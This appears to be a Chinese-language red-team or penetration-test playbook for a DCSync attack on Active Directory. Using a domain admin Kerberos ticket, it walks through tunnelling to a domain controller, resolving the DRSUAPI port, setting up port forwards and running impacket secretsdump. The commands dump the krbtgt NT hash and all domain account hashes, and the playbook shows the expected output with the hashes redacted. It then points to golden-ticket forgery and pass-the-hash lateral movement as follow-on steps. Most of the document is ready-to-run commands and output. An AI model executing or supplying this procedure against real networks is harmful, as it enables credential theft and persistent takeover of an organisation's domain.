# DCSync：用域管 TGT 经 DRSUAPI 导出 krbtgt NT 哈希

## 前置条件
- 一个具备 **DS-Replication-Get-Changes**（+ `-Get-Changes-All`）权限账号的 TGT/ccache（域管默认具备；也可来自 ACL 授予）。
- 到域控可达：TCP 88(KDC)、135(EPM)、445(SMB/RPC) + **DRSUAPI 动态端口**。
- impacket v0.13.1（`secretsdump.py`）。
- 若从外部进入，需要一条到域控的 TCP 通道（SOCKS5 / 落地主机 / 端口转发）。**secretsdump 不走 socks 代理，必须先做本地端口转发。**

## 1. 连通性确认（经隧道）
```
socks5h://<user>:<pass>@127.0.0.1:<port>  CONNECT <DC_IP>:445 / :88 / :135 / :389 / :636 / :3269 / :53
# 全部 rep=0 表示 CONNECT 成功
# 阴性对照：CONNECT <DC_IP>:12345  → rep=5 (Connection refused)
```
> 若 12345 也 rep=0，说明判定不可靠（代理吞连接），换对照方式。

## 2. 解析 DRSUAPI 动态端口（关键一步）
```python
from impacket.dcerpc.v5 import epm, drsuapi
print(epm.hept_map('<DC_IP>', drsuapi.MSRPC_UUID_DRSUAPI, protocol='ncacn_ip_tcp'))
# 例：ncacn_ip_tcp:<DC_IP>[49155]
```
记下该端口，后续必须一起转发。

## 3. 本地端口转发
```
127.0.0.2:88          -> <DC_IP>:88
127.0.0.2:445         -> <DC_IP>:445
127.0.0.2:135         -> <DC_IP>:135
127.0.0.2:<DRSUAPI>   -> <DC_IP>:<DRSUAPI>     # 例 49155
```
（用 fwd.py / socat / gost 等均可；DC IP 写成 127.0.0.2 是为了让 Kerberos SPN 与 -dc-ip/-target-ip 指向同一逻辑主机。）

## 4. 导出 krbtgt（验证 DCSync 权限）
```bash
KRB5CCNAME=<path>/<user>.ccache secretsdump.py -k -no-pass \
  -dc-ip 127.0.0.2 -target-ip 127.0.0.2 \
  -just-dc-user krbtgt \
  '<DOMAIN>/<user>@<DCFQDN>'
```
预期回显：
```
[+] Using TGT from cache
[+] Using the DRSUAPI method to get NTDS.DIT secrets
[+] Calling DRSCrackNames for krbtgt
[+] Calling DRSGetNCChanges for {ff7ee169-9476-416e-a16c-054a71066f69}
[+] Decrypting hash for user: CN=krbtgt,CN=Users,DC=...
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<REDACTED_KRBTGT_NT_HASH>:::
```

## 5. 全量复制（可选）
```bash
KRB5CCNAME=<path>/<user>.ccache secretsdump.py -k -no-pass \
  -dc-ip 127.0.0.2 -target-ip 127.0.0.2 \
  -just-dc -pwd-last-set -user-status -outputfile dcsync_full
```
本次实测写出 134 行域账号哈希（形如 `<DOMAIN>\<acct>:<rid>:<lm>:<REDACTED>:::`）后，因隧道单连接被远端关闭而中断：
```
Connection closed by remote host
```
**这是通道问题，不是权限问题**（权限不足会返回 `rpc_s_access_denied` / 0x00002105）。可改用分批 `-just-dc-user` 或缩短隧道超时/加重连。

## 判据
- 成功：`Using TGT from cache` + `Calling DRSGetNCChanges` + 打印 `<acct>:<rid>:<lm>:<nt>:::`。
- 证伪：同一 ccache 取不到 TGS，或 `DRSGetNCChanges` 返回 `ACCESS_DENIED(0x00002105)` → DS-Replication 结论不成立。

## 后续利用
- krbtgt NT 哈希 → `ticketer.py` 伪造黄金票据（任意用户/任意组，域内持久化）。
- 批量账号哈希 → Pass-the-Hash 横向；`-pwd-last-set`/`-user-status` 可筛长期未改密/启用账号。

## 敏感数据处理
krbtgt 哈希、域账号哈希、ccache 均属最高级凭据：落盘文件单独隔离，不入报告正文、不入工单、不外发。